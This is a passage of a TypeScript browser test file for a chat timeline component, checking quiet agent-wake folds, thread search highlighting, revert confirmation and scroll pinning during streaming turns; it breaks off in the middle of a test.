import { AudioPreview } from "../files/AudioPreview";
import { cdp, page, userEvent } from "vite-plus/test/browser";
import { RegistryContext } from "@effect/atom-react";
import { ASSISTANT_CITATION_MAX_TEXT_LENGTH } from "@t3tools/contracts/assistantCitations";
import {
  CheckpointId,
  CheckpointRef,
  CheckpointScopeId,
  EnvironmentId,
  MessageId,
  NodeId,
  RunId,
  RuntimeRequestId,
  TurnItemId,
  ScheduledTaskId,
  ThreadId,
} from "@t3tools/contracts/baseSchemas";
import { ComposerContextId, type ResponseContextRecord } from "@t3tools/contracts/composerContext";
import type { OrchestrationV2Subagent } from "@t3tools/contracts/orchestrationV2";
import { ProviderDriverKind, ProviderInstanceId } from "@t3tools/contracts/providerInstance";
import { DEFAULT_CLIENT_SETTINGS } from "@t3tools/contracts/settings";
import { type LegendListRef } from "@legendapp/list/react";
import {
  createRef,
  Profiler,
  useRef,
  useState,
  type ComponentProps,
  type ReactElement,
} from "react";
import { createPortal } from "react-dom";
import * as DateTime from "effect/DateTime";
import * as Atom from "effect/reactivity/Atom";
import * as AsyncResult from "effect/reactivity/AsyncResult";
import * as AtomRegistry from "effect/reactivity/AtomRegistry";
import { describe, expect, it, onTestFinished, vi } from "vite-plus/test";

import "~/index.css";
import { appAtomRegistry } from "~/rpc/atomRegistry";
import { environmentThreadDetails } from "../../state/threads";
import { act, fakeTimers, render, stubGlobal } from "../../../test/render";
import { observeResize } from "~/lib/observeResize";
import { findAssistantCitationSourceAnchor } from "~/lib/assistantTextSelection";
import { RevertConfirmHost, openRevertConfirm } from "./ChatOverlayHosts";
import { MessagesTimeline } from "./MessagesTimeline";
import { ThreadFindTimelineContext } from "./ThreadFindProvider";
import { ThreadTimeline } from "./ThreadTimeline";
import { CommentBox } from "./comments/CommentBox";
import { useHeldCommentsStore } from "./comments/heldCommentsStore";
import { SecretRequestCard, fillPendingSecretRequest } from "./SecretRequestCard";
import { TimelineMinimap } from "./TimelineMinimap";
import { OwnerWindowContext } from "../../lib/ownerWindow";
import { PortalContainerContext } from "../ui/portal-container";
import { SharedTooltipProvider } from "../ui/shared-tooltip";
import { ScrollToEndButton } from "./TimelineOverlays";
import { useTimelineFollow } from "./useTimelineFollow";
import { resolveTimelineIsAtEnd } from "./MessagesTimeline.logic";
import { makeStreamingTimelineFixture } from "../../test-fixtures";
import {
  type PendingApproval,
  deriveTimelineEntriesFromVisibleTurnItems,
} from "../../session-logic";
import { ViewedImagesTimelineRow } from "./TimelineWorkEntryRow";
import { thoughtPreviewMarkdown } from "./TimelineWorkEntryRow.logic";
import { wordsHast } from "~/markdown/wordsHast";
import { AfterTimelineMessageCtx, TimelineRowCtx } from "./timelineRowContext";
import { collectThreadFindRanges } from "./threadFindHighlights";
import { __setClientSettingsForTests } from "../../hooks/useSettings";
import { rememberTimelinePosition } from "./timelineScrollAnchoring";
import { formatComposerContextReference } from "@t3tools/shared/composerContextReferences";
import { serializeAssistantCitation } from "@t3tools/shared/assistantCitations";

const environmentQuery = vi.hoisted(() => ({
  error: "Pull request not found" as string | null,
  data: null as unknown,
  titles: null as Atom.Atom<AsyncResult.AsyncResult<Record<ThreadId, string>, never>> | null,
  titleEnvironments: [] as EnvironmentId[],
}));
vi.mock(import("~/state/orchestration"), async (original) => {
  const actual = await original();
  return {
    ...actual,
    orchestrationEnvironment: {
      ...actual.orchestrationEnvironment,
      threadTitles: (target) => {
        if (environmentQuery.titles === null)
          return actual.orchestrationEnvironment.threadTitles(target);
        environmentQuery.titleEnvironments.push(target.environmentId);
        return environmentQuery.titles;
      },
    },
  };
});
vi.mock(import("~/state/presentation"), async (original) => {
  const actual = await original();
  const { Atom } = await import("effect/reactivity");
  const paired = Atom.make({ connection: { phase: "connected" } });
  return {
    ...actual,
    environmentPresentations: {
      ...actual.environmentPresentations,
      presentationAtom: ((environmentId) =>
        String(environmentId) === "paired-machine"
          ? paired
          : actual.environmentPresentations.presentationAtom(
              environmentId,
            )) as typeof actual.environmentPresentations.presentationAtom,
    },
  };
});
vi.mock(import("~/state/query"), async (original) => ({
  ...(await original()),
  useEnvironmentQuery: (() => ({
    data: environmentQuery.data,
    dataUpdatedAt: 0,
    error: environmentQuery.error,
    failure: null,
    isPending: false,
    isSuccess: false,
    refresh: () => {},
  })) as never,
}));

const stubbedAsset = vi.hoisted(() => ({ url: "", failed: false }));
vi.mock(import("~/assets/assetUrls"), async (original) => {
  const actual = await original();
  return {
    ...actual,
    useAssetUrlState: ((...args: Parameters<typeof actual.useAssetUrlState>) =>
      args[1] === null
        ? { _tag: "Loading" }
        : stubbedAsset.failed
          ? { _tag: "Failure" }
          : stubbedAsset.url
            ? { _tag: "Success", url: stubbedAsset.url }
            : actual.useAssetUrlState(...args)) as typeof actual.useAssetUrlState,
    useAssetUrls: ((...args: Parameters<typeof actual.useAssetUrls>) =>
      stubbedAsset.url
        ? args[1].map(() => stubbedAsset.url)
        : actual.useAssetUrls(...args)) as typeof actual.useAssetUrls,
  };
});

const previewAccess = vi.hoisted(() => ({ granted: false }));
vi.mock(import("~/browser/previewRuntime"), async (original) => {
  const actual = await original();
  return {
    ...actual,
    isPreviewAvailableFor: ((...args) =>
      previewAccess.granted ||
      actual.isPreviewAvailableFor(...args)) as typeof actual.isPreviewAvailableFor,
  };
});
vi.mock(import("~/state/session"), async (original) => {
  const actual = await original();
  return {
    ...actual,
    readEnvironmentScope: ((...args) =>
      previewAccess.granted ||
      actual.readEnvironmentScope(...args)) as typeof actual.readEnvironmentScope,
  };
});

const ENVIRONMENT_ID = EnvironmentId.make("environment-local");
const CREATED_AT = "2026-03-17T19:12:28.000Z";

type TimelineProps = ComponentProps<typeof MessagesTimeline>;
type Entry = TimelineProps["timelineEntries"][number];

// The timeline remembers scroll position and open disclosures per thread key,
// so every render gets a fresh thread.
function baseProps(): Omit<TimelineProps, "timelineEntries"> {
  return {
    isWorking: false,
    listRef: createRef<LegendListRef | null>(),
    latestRun: null,
    turnDiffSummaries: [],
    runs: [],
    routeThreadKey: `environment-local:thread-${Math.random().toString(36).slice(2)}`,
    onOpenThread: () => {},
    onForkFromRun: async () => {},
    supportsConversationRollback: false,
    onRevertToTurnCount: () => {},
    isRevertingCheckpoint: false,
    onImageExpand: () => {},
    activeThreadEnvironmentId: ENVIRONMENT_ID,
    markdownCwd: undefined,
    resolvedTheme: "light",
    timestampFormat: "locale",
    workspaceRoot: undefined,
    anchorMessageId: null,
    onAnchorReady: () => {},
    onAnchorSizeChanged: () => {},
    contentInsetEndAdjustment: 0,
    emptyPlaceholderInset: 0,
    liveFollowEnabled: true,
    onIsAtEndChange: () => {},
  };
}

function message(
  text: string,
  overrides: Partial<Extract<Entry, { kind: "message" }>["message"]> = {},
  id = "message-1",
): Entry {
  return {
    id: `entry-${id}`,
    kind: "message",
    createdAt: CREATED_AT,
    message: {
      id: MessageId.make(id),
      role: "user",
      text,
      runId: null,
      createdAt: CREATED_AT,
      updatedAt: CREATED_AT,
      streaming: false,
      ...overrides,
    },
  };
}

function work(id: string, entry: Record<string, unknown>): Entry {
  return {
    id,
    kind: "work",
    createdAt: CREATED_AT,
    entry: { id, createdAt: CREATED_AT, ...entry },
  } as Entry;
}

function v2Item(type: string, fields: Record<string, unknown>) {
  const id = (fields.id as string | undefined) ?? type;
  return {
    position: 0,
    visibility: "local",
    sourceThreadId: "thread-1",
    sourceItemId: id,
    item: {
      id,
      threadId: "thread-1",
      runId: "run-1",
      nodeId: null,
      providerThreadId: null,
      providerTurnId: null,
      nativeItemRef: null,
      parentItemId: null,
      ordinal: 0,
      status: "completed",
      title: null,
      startedAt: null,
      completedAt: null,
      updatedAt: {},
      type,
      ...fields,
    },
  } as never;
}

async function renderElement(element: ReactElement, options: { router?: false } = {}) {
  const container = document.createElement("div");
  container.style.cssText = "height: 1200px; width: 900px; display: flex; flex-direction: column;";
  const screen = await render(element, { container, ...options });
  const buttons = (name: string | RegExp) =>
    [...container.querySelectorAll<HTMLElement>("button, [role=button]")].filter((button) => {
      const label = button.getAttribute("aria-label") ?? button.textContent ?? "";
      return typeof name === "string" ? label === name : name.test(label);
    });
  return Object.assign(screen, {
    text: () => container.textContent ?? "",
    buttons,
    button: (name: string | RegExp) => {
      const [match] = buttons(name);
      if (!match) throw new Error(`Missing button: ${String(name)}`);
      return match;
    },
  });
}

function renderTimeline(entries: ReadonlyArray<Entry>, props: Partial<TimelineProps> = {}) {
  return renderElement(
    <MessagesTimeline {...baseProps()} timelineEntries={entries as Entry[]} {...props} />,
  );
}

async function click(element: HTMLElement) {
  await act(async () => element.click());
}

function openThreadsAtLastUserMessage(): Disposable {
  __setClientSettingsForTests({ ...DEFAULT_CLIENT_SETTINGS, openThreadsAtLastUserMessage: true });
  return { [Symbol.dispose]: () => __setClientSettingsForTests(DEFAULT_CLIENT_SETTINGS) };
}

function setup({ scheduledTasks = [] as ReadonlyArray<{ id: string; title: string }> } = {}) {
  environmentQuery.error = "Pull request not found";
  environmentQuery.data = { tasks: scheduledTasks };
}

it("opens a quiet Chief wake with the keyboard and keeps its attached line visible on a phone", async () => {
  const runId = RunId.make("chief-wake");
  const deliveredAt = "2026-03-08T06:05:00Z";
  const text =
    "3 messages from other chats:\n" +
    "From Review Desk (local) · thread review-thread · sent 2026-03-08T05:58Z (this chat has since stopped)\n" +
    "The checks passed on staging.\n\n" +
    "From Release Desk (local) · thread release-thread · sent 2026-03-08T06:02Z\n" +
    "The release is ready.\n\n" +
    'From Build Desk (remote) · thread "build-thread" on linked environment "test-box" · sent 2026-03-08T05:59Z\n' +
    "BuildStatusWithoutWordBreaks".repeat(1_500) +
    "\nThat is the end of the batch.";
  const reply = "Chief checked the results.";
  const earlier = "I’ll compare the logs.";
  const entries = [
    {
      ...message(
        text,
        { runId, createdBy: "agent", creationSource: "server", createdAt: deliveredAt },
        "chief-tell:chief:held:1",
      ),
      createdAt: deliveredAt,
    },
    message(earlier, { runId, role: "assistant" }, "earlier"),
    work("read-logs", { runId, tone: "tool", label: "Read logs", itemType: "dynamic_tool" }),
    work("compare", { runId, tone: "tool", label: "Compare results", itemType: "dynamic_tool" }),
    message(reply, { runId, role: "assistant" }, "chief-reply"),
  ];
  const { innerWidth, innerHeight } = window;
  const session = cdp();
  await page.viewport(390, 844);
  try {
    await session.send("Emulation.setTimezoneOverride", { timezoneId: "America/Chicago" });
    const container = document.createElement("div");
    container.style.cssText = "height: 700px; display: flex; flex-direction: column;";
    await using screen = await render(
      <AfterTimelineMessageCtx
        value={(id) => (id === "chief-reply" ? <p>Handed on to Review Desk</p> : null)}
      >
        <MessagesTimeline
          {...baseProps()}
          routeThreadKey="environment-local:chief"
          timestampFormat="12-hour"
          timelineEntries={entries}
          chiefQuietRuns={new Map([[runId, "muted"]])}
        />
      </AfterTimelineMessageCtx>,
      { container },
    );
    const fold = page.getByRole("button", { name: /3 chats reported back/ });
    await expect.element(fold).toHaveAttribute("aria-expanded", "false");
    await expect.element(page.getByText("Handed on to Review Desk")).toBeVisible();
    expect(page.getByText(reply).query()).toBeNull();
    expect(page.getByText(earlier).query()).toBeNull();
    (fold.element() as HTMLElement).focus();
    await userEvent.keyboard("{Enter}");
    await expect.element(fold).toHaveAttribute("aria-expanded", "true");
    await expect
      .element(page.getByRole("button", { name: /The release is ready.*Release Desk.*12:02\sAM/ }))
      .toBeVisible();
    await page
      .getByRole("button", { name: /The checks passed on staging.*Review Desk.*11:58\sPM/ })
      .click();
    await expect.element(page.getByText("This chat has since stopped")).toBeVisible();
    await expect.element(page.getByText(earlier)).toBeVisible();
    await expect.element(page.getByText(reply)).toBeVisible();
    expect(screen.container.textContent).not.toContain("review-thread");
    expect(screen.container.textContent).not.toContain("That is the end of the batch.");
    await page.getByRole("button", { name: /Build Desk/ }).click();
    expect(screen.container.textContent).not.toContain("That is the end of the batch.");
    const showAll = page.getByRole("button", { name: "Show all", exact: true });
    await showAll.click();
    expect(screen.container.textContent).toContain("That is the end of the batch.");
    expect(screen.container.textContent).not.toMatch(
      /review-thread|release-thread|build-thread|test-box|05:59Z/,
    );
    expect(screen.container.scrollWidth).toBeLessThanOrEqual(screen.container.clientWidth);
    await page.getByRole("button", { name: "Show less", exact: true }).click();
    expect(screen.container.textContent).not.toContain("That is the end of the batch.");
  } finally {
    await session.send("Emulation.setTimezoneOverride", { timezoneId: "" });
    await page.viewport(innerWidth, innerHeight);
  }
});

it("gives a chat's question its own line, and Find opens the message that holds a match", async () => {
  const runId = RunId.make("chief-question");
  const id = "chief-tell:chief:held:2";
  const text =
    "2 messages from other chats, most urgent first:\n" +
    "From Calendar sync (local) · thread sync · sent 2026-03-08T06:02Z\n" +
    "Question: Can the retry go?\nWithout an answer: Nothing, I'll wait\n\nBoth tests are fixed.\n\n" +
    "From Search rewrite (local) · thread search · sent 2026-03-08T06:01Z\n" +
    "Result: The import is live.\n\nThe first page loads quickly.";
  const entries = [
    message(text, { runId, createdBy: "agent", creationSource: "server" }, id),
    message("Yes, take it out.", { runId, role: "assistant" }, "chief-reply"),
  ];
  const timeline = (query: string, entryId = `entry-${id}`) => (
    <ThreadFindTimelineContext
      value={{
        findOpen: query !== "",
        findExpanded: false,
        findQuery: query,
        activeFindMatch: query === "" ? null : { entryId, runId, occurrence: 0 },
        findNavigationId: 0,
      }}
    >
      <MessagesTimeline
        {...baseProps()}
        timelineEntries={entries}
        chiefQuietRuns={new Map([[runId, "muted"]])}
      />
    </ThreadFindTimelineContext>
  );
  await using screen = await render(timeline(""));
  await expect
    .element(page.getByRole("button", { name: /Search rewrite reported back/ }))
    .toBeVisible();
  const question = page.getByRole("button", { name: /Calendar sync asked Chief/ });
  await expect.element(page.getByText("Chief: Yes, take it out.")).toBeVisible();
  await question.click();
  await expect.element(page.getByText("Yes, take it out.")).toBeVisible();
  await question.click();
  expect(page.getByText("The first page loads quickly.").query()).toBeNull();

  const highlighted = () =>
    [...(CSS.highlights.get("t3-thread-find-active") ?? [])].map((range) => String(range));
  await screen.rerender(timeline("take it out", "entry-chief-reply"));
  await expect.poll(highlighted).toEqual(["take it out"]);
  await screen.rerender(timeline("loads quickly"));
  await expect.element(page.getByText("The first page loads quickly.")).toBeVisible();
  await expect.poll(highlighted).toEqual(["loads quickly"]);
  await screen.rerender(timeline(""));
  expect(page.getByText("The first page loads quickly.").query()).toBeNull();
});

it("keeps a long quiet wake label readable at 390 px when closed or opened", async () => {
  const { innerWidth, innerHeight } = window;
  const session = cdp();
  await page.viewport(390, 844);
  try {
    await session.send("Emulation.setTimezoneOverride", { timezoneId: "UTC" });
    const runs = Array.from({ length: 12 }, (_, index) => RunId.make(`wake-${index}`));
    const createdAt = "2026-03-17T10:02:00Z";
    await using screen = await renderTimeline(
      runs.map((runId) => ({
        ...message("The checks passed.", { runId, createdAt, createdBy: "agent" }, runId),
        createdAt,
      })),
      {
        chiefQuietRuns: new Map(runs.map((runId) => [runId, "muted"] as const)),
        timestampFormat: "12-hour",
      },
    );
    const label = "Woke 12 times since 10:02 AM · nothing needed you";
    const fold = page.getByRole("button", { name: label, exact: true });
    const expectLabelToFit = () => {
      const button = fold.element();
      const text = button.querySelector("span")!;
      expect(text.scrollWidth).toBeLessThanOrEqual(text.clientWidth);
      expect(getComputedStyle(text).whiteSpace).toBe("normal");
      expect(button.parentElement?.textContent?.replace(/\s+/g, " ").trim()).toBe(label);
      expect(screen.container.scrollWidth).toBeLessThanOrEqual(screen.container.clientWidth);
    };

    await expect.element(fold).toBeVisible();
    expectLabelToFit();
    await fold.click();
    await expect.element(fold).toHaveAttribute("aria-expanded", "true");
    expectLabelToFit();
  } finally {
    await session.send("Emulation.setTimezoneOverride", { timezoneId: "" });
    await page.viewport(innerWidth, innerHeight);
  }
});

it("puts an interrupted agent turn under a stopped-early wake and leaves its reply visible", async () => {
  const runId = RunId.make("interrupted-wake");
  const providerInstanceId = ProviderInstanceId.make("codex");
  const input = "From Review Desk\nThe new labels have arrived.";
  const partialReply = "I started checking the labels.";
  const personInput = "Can you check the opening time?";
  await using screen = await renderTimeline(
    [
      message(input, { runId, createdBy: "agent", creationSource: "mcp" }, "agent-input"),
      message(partialReply, { runId, role: "assistant" }, "partial-reply"),
      message(personInput, { createdBy: "user" }, "person-input"),
    ],
    {
      chiefQuietRuns: new Map([[runId, null]]),
      runs: [
        {
          id: runId,
          threadId: ThreadId.make("chief-thread"),
          status: "interrupted",
          ordinal: 1,
          providerInstanceId,
          modelSelection: { instanceId: providerInstanceId, model: "gpt-5.4" },
          providerThreadId: null,
          userMessageId: MessageId.make("agent-input"),
          rootNodeId: null,
          activeAttemptId: null,
          requestedAt: DateTime.makeUnsafe("2026-12-01T10:00:00.000Z"),
          startedAt: DateTime.makeUnsafe("2026-12-01T10:00:00.000Z"),
          completedAt: DateTime.makeUnsafe("2026-12-01T10:00:05.000Z"),
          checkpointId: null,
          contextHandoffId: null,
        },
      ],
    },
  );

  const fold = page.getByRole("button", { name: /^Woke at .+ · stopped early$/ });
  await expect.element(fold).toHaveAttribute("aria-expanded", "false");
  await expect.element(page.getByText(partialReply)).toBeVisible();
  const bubbles = screen.container.querySelectorAll("[data-user-message-bubble]");
  expect(bubbles).toHaveLength(1);
  expect(bubbles[0]?.textContent).toContain(personInput);
  expect(screen.container.textContent).not.toContain("The new labels have arrived.");
  await fold.click();
  await expect.element(page.getByText(/The new labels have arrived/)).toBeVisible();
});

it.each(["failed", "due-reminder", "ready-to-try"] as const)(
  "avoids the quiet label above a %s reply",
  async (wakeClass) => {
    const runId = RunId.make("chief-wake");
    await using screen = await renderTimeline(
      [
        message("From Review Desk", { runId, createdBy: "agent" }, "chief-tell:chief:held:1"),
        message("Please check the release.", { runId, role: "assistant" }, "chief-reply"),
      ],
      { chiefQuietRuns: new Map([[runId, wakeClass]]) },
    );
    await expect.element(page.getByText("Please check the release.")).toBeVisible();
    expect(screen.button(/^Woke at /).textContent).not.toContain("nothing needed you");
  },
);

const TASK_ID = ScheduledTaskId.make("task-1");
const AUTOMATION_PROMPT = "Triage the inbox\n\nLabel every new issue and close duplicates.";

it("opens Edit on the first destination prompt and only offers a conversation rewind", async () => {
  const props = baseProps();
  const runs = ["failed", "destination", "later"].map((id) => RunId.make(id));
  const entries = runs.map((runId) => message(runId, { runId, inputIntent: "turn_start" }, runId));
  const onConfirm = vi.fn();
  const capturedAt = DateTime.makeUnsafe(CREATED_AT);
  const projection = {
    checkpointScopes: [],
    checkpoints: [
      {
        id: CheckpointId.make("before-destination"),
        scopeId: CheckpointScopeId.make("root"),
        threadId: ThreadId.make("thread"),
        runId: null,
        nodeId: NodeId.make("destination"),
        parentCheckpointId: null,
        ordinalWithinScope: 1,
        appRunOrdinal: null,
        ref: CheckpointRef.make("refs/t3/baseline"),
        status: "ready" as const,
        files: [],
        capturedAt,
        conversationOnly: true as const,
      },
    ],
  };
  await using screen = await renderElement(
    <RegistryContext value={appAtomRegistry}>
      <MessagesTimeline
        {...props}
        timelineEntries={entries}
        supportsConversationRollback
        availableRevertTurnCounts={new Map(runs.map((id, index) => [id, index + 1]))}
        onRevertToTurnCount={(turnCount, messageId) =>
          openRevertConfirm(props.routeThreadKey, { turnCount, messageId })
        }
      />
      <RevertConfirmHost
        threadKey={props.routeThreadKey}
        environmentId={ENVIRONMENT_ID}
        projection={projection}
        worktreePath="/worktree"
        taskFolderPath={null}
        onConfirm={onConfirm}
      />
    </RegistryContext>,
  );
  const edits = screen.getByRole("button", { name: "Edit from here" });
  await expect.element(edits.nth(1)).toBeEnabled();
  await edits.first().click();
  await expect.element(page.getByRole("button", { name: "Revert files too" })).toBeDisabled();
  await page.getByRole("button", { name: "Revert and keep changes" }).click();
  expect(onConfirm).toHaveBeenCalledWith(1, MessageId.make("destination"), false);
});

describe("MessagesTimeline work rows", () => {
  it("stays at the end when a shorter question reveals an unmeasured earlier reply", async () => {
    setup();
    const props = baseProps();
    const runId = RunId.make("active");
    const entries = [
      message("Run the checks.", {}, "earlier-prompt"),
      message("Previous result.\n\n".repeat(36), { role: "assistant" }, "earlier-reply"),
      message("Start another run.", { runId }, "prompt"),
      ...Array.from({ length: 12 }, (_, i) =>
        message(`Checking ${i}.`, { role: "assistant", runId }, `check-${i}`),
      ),
      work("question", {
        runId,
        label: "Input requested",
        itemType: "user_input_request",
        tone: "tool",
      }),
      message("Still working.", { role: "assistant", runId }, "last"),
    ];
    const initialInset = 500;
    const shrunkInset = 275;
    const timeline = (inset: number) => (
      <div style={{ height: 748, width: 900, display: "flex", flexDirection: "column" }}>
        <MessagesTimeline
          {...props}
          timelineEntries={entries}
          isWorking
          runningRunId={runId}
          awaitingUser="input"
          contentInsetEndAdjustment={inset}
        />
      </div>
    );
    await using screen = await render(timeline(initialInset));
    const viewport = props.listRef.current!.getScrollableNode()!;
    const distance = () => viewport.scrollHeight - viewport.clientHeight - viewport.scrollTop;
    await vi.waitFor(() => {
      expect(screen.container.textContent).toContain("Still working.");
      expect(viewport.scrollTop).toBeGreaterThan(0);
      expect(distance()).toBeLessThanOrEqual(1);
    });
    const shortfalls: number[] = [];
    // Scroll events dispatch a frame late, so one can read the content after the revealed reply
    // grew it but before Legend pins the end. Skip the two positions that were the end when set:
    // the initial pin, and the browser's clamp when the shrinking inset shortens the content.
    const settledScrollTop = viewport.scrollTop;
    const clampedScrollTop = settledScrollTop - (initialInset - shrunkInset);
    viewport.addEventListener("scroll", () => {
      const top = viewport.scrollTop;
      if (top !== settledScrollTop && top !== clampedScrollTop) shortfalls.push(distance());
    });

    await screen.rerender(timeline(shrunkInset));
    await vi.waitFor(() => {
      expect(viewport.textContent).toContain("Previous result.");
      expect(shortfalls.length).toBeGreaterThan(0);
      expect(distance()).toBeLessThanOrEqual(1);
    });
    expect(Math.max(...shortfalls)).toBeLessThanOrEqual(1);
  });

  it.each([
    { targetEnvironment: ENVIRONMENT_ID, href: `/${ENVIRONMENT_ID}/older-thread`, refresh: true },
    {
      targetEnvironment: "linked-machine",
      href: `/linked/${ENVIRONMENT_ID}/linked-machine/older-thread`,
      refresh: false,
    },
  ])(
    "links a thread read using its recorded title and environment",
    async ({ targetEnvironment, href, refresh }) => {
      setup();
      const titles = Atom.make<AsyncResult.AsyncResult<Record<ThreadId, string>, never>>(
        AsyncResult.initial(),
      );
      const registry = AtomRegistry.make();
      using _registry = { [Symbol.dispose]: () => registry.dispose() };
      environmentQuery.titles = titles;
      environmentQuery.titleEnvironments = [];
      onTestFinished(() => {
        environmentQuery.titles = null;
      });
      const projectedItem = v2Item("dynamic_tool", {
        runId: null,
        toolName: "mcp__t3-code__t3_thread_read",
        input: { threadId: "older-thread" },
        output: {
          thread: {
            threadId: "older-thread",
            title: "Recorded title",
            link: `[Recorded title](t3-thread://v2/${targetEnvironment}/older-thread)`,
          },
        },
        outputOmitted: true,
        updatedAt: DateTime.makeUnsafe(CREATED_AT),
      });
      const entries = deriveTimelineEntriesFromVisibleTurnItems({
        visibleTurnItems: [projectedItem],
        optimisticMessages: [],
      });
      const props = baseProps();
      await using screen = await renderElement(
        <RegistryContext value={registry}>
          <MessagesTimeline {...props} timelineEntries={entries} />
        </RegistryContext>,
      );
      await expect
        .element(screen.getByRole("link", { name: "Recorded title" }))
        .toHaveAttribute("href", href);
      if (refresh) {
        expect(new Set(environmentQuery.titleEnvironments)).toEqual(new Set([targetEnvironment]));
        await act(() =>
          registry.set(
            titles,
            AsyncResult.success({ [ThreadId.make("older-thread")]: "Current title" }),
          ),
        );
        await expect
          .element(screen.getByRole("link", { name: "Current title" }))
          .toHaveAttribute("href", href);
      } else {
        expect(environmentQuery.titleEnvironments).toEqual([]);
      }
    },
  );

  it("keeps following a streaming turn after a heading is expanded at the bottom", async () => {
    const props = { ...baseProps(), isWorking: true };
    const runId = RunId.make("live-run");
    const container = document.createElement("div");
    container.style.cssText =
      "height: min(600px, 100vh); width: 900px; display: flex; flex-direction: column;";
    const entries = [
      ...Array.from({ length: 12 }, (_, index) =>
        message(`Earlier context ${index}`, {}, `context-${index}`),
      ),
      message("Progress details\n\n".repeat(50), { role: "assistant", runId }, "progress"),
      // Two tools keep the long progress message folded so the heading is visible at the bottom.
      work("work-step", { runId, label: "Ran check", tone: "tool" }),
      work("work-test", { runId, label: "Ran tests", tone: "tool" }),
      message("Done", { role: "assistant", runId }, "final"),
    ];
    await using screen = await render(<MessagesTimeline {...props} timelineEntries={entries} />, {
      container,
    });
    const heading = screen.getByRole("button", { name: /^Worked for/ });
    await expect.element(heading).toHaveStyle({ pointerEvents: "auto" });
    const viewport = props.listRef.current!.getScrollableNode()!;
    const distanceFromEnd = () =>
      viewport.scrollHeight - viewport.clientHeight - viewport.scrollTop;
    await vi.waitFor(() => expect(distanceFromEnd()).toBeLessThan(2));
    await heading.click();
    await screen.rerender(
      <MessagesTimeline
        {...props}
        timelineEntries={[
          ...entries,
          message("Streamed reply\n\n".repeat(40), { role: "assistant", runId }, "streamed"),
        ]}
      />,
    );
    await vi.waitFor(() => expect(distanceFromEnd()).toBeLessThan(2));
  });

  it("keeps a turn the reader expanded open when the next run starts", async () => {
    const readRunId = RunId.make("read-run");
    const nextRunId = RunId.make("next-run");
    const settled = { startedAt: CREATED_AT, completedAt: CREATED_AT };
    const entries = [
      message("Check the services", { runId: readRunId }, "prompt"),
      message("Interim findings", { role: "assistant", runId: readRunId }, "interim"),
      work("work-step", { runId: readRunId, label: "Ran check", tone: "tool" }),
      work("work-test", { runId: readRunId, label: "Ran tests", tone: "tool" }),
      message("Done", { role: "assistant", runId: readRunId }, "final"),
    ];
    const props = {
      ...baseProps(),
      latestRun: { runId: readRunId, status: "completed" as const, ...settled },
    };
    await using screen = await renderElement(
      <MessagesTimeline {...props} timelineEntries={entries} />,
    );
    await click(screen.button(/^Worked for/));
    expect(screen.text()).toContain("Interim findings");

    await screen.rerender(
      <MessagesTimeline
        {...props}
        isWorking
        runningRunId={nextRunId}
        latestRun={{
          runId: nextRunId,
          status: "running",
          startedAt: CREATED_AT,
          completedAt: null,
        }}
        timelineEntries={[...entries, message("Follow-up", { runId: nextRunId }, "follow-up")]}
      />,
    );

    expect(screen.text()).toContain("Follow-up");
    expect(screen.text()).toContain("Interim findings");
  });

  it("pins the live end immediately when the timeline narrows or shrinks during a turn", async () => {
    const props = { ...baseProps(), isWorking: true };
    const runId = RunId.make("live-run");
    const container = document.createElement("div");
    container.style.cssText =
      "height: min(600px, 100vh); width: 900px; display: flex; flex-direction: column;";
    const wrappedParagraph =
      "Narrowing the chat column during an active turn rewraps every mounted paragraph onto more lines and pushes the latest output below the viewport unless end pinning snaps instead of smooth scrolling. ".repeat(
        8,
      );
    const reply = (id: string) =>
      message(`${wrappedParagraph}\n\n${wrappedParagraph}`, { role: "assistant", runId }, id);
    const entries = [
      ...Array.from({ length: 6 }, (_, index) =>
        message(`Earlier context ${index}: ${wrappedParagraph}`, {}, `context-${index}`),
      ),
      reply("progress"),
    ];
    // The app shell subscribes to the shared resize observer before any list mounts, so it is
    // notified before Legend measures the resized viewport and rewrapped rows.
    const shell = document.body.appendChild(document.createElement("div"));
    onTestFinished(() => shell.remove());
    onTestFinished(observeResize(shell, () => {}));
    await using screen = await render(<MessagesTimeline {...props} timelineEntries={entries} />, {
      container,
    });
    const viewport = props.listRef.current!.getScrollableNode()!;
    const distanceFromEnd = () =>
      viewport.scrollHeight - viewport.clientHeight - viewport.scrollTop;
    await vi.waitFor(() => expect(distanceFromEnd()).toBeLessThan(2));
    using scrollTo = vi.spyOn(viewport, "scrollTo");
    const pinnedEnd = (behavior: ScrollBehavior) =>
      vi.waitFor(() => {
        expect(scrollTo).toHaveBeenLastCalledWith(expect.objectContaining({ behavior }));
        expect(distanceFromEnd()).toBeLessThan(2);
      });

    // Read after Legend's resize observers and their microtasks, before the frame paints.
    const distanceAfterResize = (change: () => void) =>
      new Promise<number>((resolve) => {
        const observer = new ResizeObserver(() => {
          observer.disconnect();
          resolve(distanceFromEnd());
        });
        observer.observe(viewport);
        change();
      });

    // Start a smooth streaming pin, then narrow the viewport while it is running.
    await screen.rerender(
      <MessagesTimeline {...props} timelineEntries={[...entries, reply("first")]} />,
    );
    await vi.waitFor(() =>
      expect(scrollTo).toHaveBeenCalledWith(expect.objectContaining({ behavior: "smooth" })),
    );
    expect(
      await distanceAfterResize(() => {
        container.style.width = "380px";
      }),
    ).toBeLessThan(2);
    await pinnedEnd("instant");

    // Normal streaming growth with a steady viewport still scrolls smoothly.
    await screen.rerender(
      <MessagesTimeline
        {...props}
        timelineEntries={[...entries, reply("first"), reply("second")]}
      />,
    );
    await pinnedEnd("smooth");

    // Shrinking height (terminal drawer) pins immediately, including concurrent row growth
    // and while scrollToOffset temporarily clears Legend's isFollowingEnd.
    const newestRow = viewport.querySelectorAll<HTMLElement>("[data-timeline-row-id]");
    const lastRow = newestRow[newestRow.length - 1]!;
    expect(
      await distanceAfterResize(() => {
        lastRow.style.paddingBottom = "180px";
        container.style.height = "300px";
      }),
    ).toBeLessThan(2);
    expect(
      await distanceAfterResize(() => {
        void props.listRef.current!.scrollToOffset({
          offset: viewport.scrollHeight - viewport.clientHeight,
          animated: false,
        });
        expect(props.listRef.current!.getState().isFollowingEnd).toBe(false);
        container.style.width = "320px";
      }),
    ).toBeLessThan(2);

    // A reader scrolled up in history is never pulled back to the end on resize.
    viewport.scrollTop = 0;
    await vi.waitFor(() => expect(props.listRef.current!.getState().isFollowingEnd).toBe(false));
    scrollTo.mockClear();
    expect(
      await distanceAfterResize(() => {
        container.style.width = "640px";
      }),
    ).toBeGreaterThan(500);
    expect(scrollTo).not.toHaveBeenCalled();
  });

  it.each(["delegated", "legacy", "missing"] as const)(
    "uses the reported task for %s completion notifications",
    async (source) => {
      setup();
      const now = DateTime.makeUnsafe(CREATED_AT);
      const childThreadId = ThreadId.make("shared-child");
      const task = (
